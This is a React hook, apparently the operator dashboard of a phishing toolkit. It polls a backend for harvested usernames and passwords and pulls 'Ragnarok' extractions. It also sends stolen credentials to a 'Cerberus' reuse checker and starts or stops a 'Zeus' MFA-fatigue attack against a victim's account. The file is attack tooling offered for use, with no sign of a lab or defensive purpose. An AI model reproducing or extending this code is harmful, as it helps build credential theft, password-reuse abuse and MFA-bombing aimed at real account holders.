import { useState, useCallback, useEffect, useRef } from 'react';
import { useLogs } from '../context/LogContext';

export function useIntercept() {
    const { addLog } = useLogs();
    const [credentials, setCredentials] = useState([]);
    const lastCredCount = useRef(0);
    const [cerberusResults, setCerberusResults] = useState({});
    const [zeusAttacks, setZeusAttacks] = useState({});
    const [ragnarokExtractions, setRagnarokExtractions] = useState([]);

    const fetchCredentials = useCallback(async () => {
        try {
            const res = await fetch('/api/phisher/credentials');
            if (res.ok) {
                const data = await res.json();
                setCredentials(data);
                if (data.length > lastCredCount.current) {
                    addLog(`[+] New credential capture detected! Total: ${data.length}`, 'SUCCESS');
                    lastCredCount.current = data.length;
                }
            }

            // Fetch Ragnarok extractions as well
            const ragnarokRes = await fetch('/api/phisher/ragnarok/extractions');
            if (ragnarokRes.ok) {
                const ragnarokData = await ragnarokRes.json();
                setRagnarokExtractions(ragnarokData);
            }
        } catch (e) {
            console.error("Failed to fetch credentials/ragnarok:", e);
        }
    }, [addLog]);

    const handleCheckReuse = useCallback(async (cred, index) => {
        const user = cred.username;
        const pwd = cred.password;
        addLog(`[*] Requesting Cerberus check for ${user}`, 'INFO');
        try {
            const res = await fetch('/api/cerberus/check', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username: user, password: pwd })
            });
            const data = await res.json();
            setCerberusResults(prev => ({ ...prev, [index]: data }));
            addLog(`[+] Cerberus check completed for ${user}`, 'SUCCESS');
        } catch (e) {
            console.error("Cerberus check failed:", e);
            addLog(`[-] Cerberus check failed for ${user}: ${e.message}`, 'ERROR');
        }
    }, [addLog]);

    const handleLaunchZeus = useCallback(async (cred, index) => {
        const target = cred.username;
        addLog(`[*] Launching Zeus MFA Fatigue on ${target}`, 'WARNING');
        try {
            const res = await fetch('/api/phisher/zeus/launch', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target, type: 'fatigue' })
            });
            if (res.ok) {
                setZeusAttacks(prev => ({ ...prev, [index]: { status: 'running' } }));
                addLog(`[+] Zeus attack initiated against ${target}`, 'SUCCESS');
            } else {
                addLog(`[-] Zeus launch failed`, 'ERROR');
            }
        } catch (e) {
            console.error("Zeus launch failed:", e);
            addLog(`[-] Zeus error: ${e.message}`, 'ERROR');
        }
    }, [addLog]);

    const handleStopZeus = useCallback(async (index) => {
        addLog(`[*] Stopping Zeus attack vector`, 'INFO');
        try {
            const res = await fetch('/api/phisher/zeus/stop', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target: 'stub' }) // Backend should know based on session/context if simplified
            });
            if (res.ok) {
                setZeusAttacks(prev => {
                    const next = { ...prev };
                    delete next[index];
                    return next;
                });
                addLog(`[+] Zeus attack stopped`, 'SUCCESS');
            }
        } catch (e) {
            console.error("Zeus stop failed:", e);
            addLog(`[-] Zeus stop error: ${e.message}`, 'ERROR');
        }
    }, [addLog]);

    return {
        credentials,
        fetchCredentials,
        ragnarokExtractions,
        cerberusResults,
        zeusAttacks,
        handleCheckReuse,
        handleLaunchZeus,
        handleStopZeus
    };
}
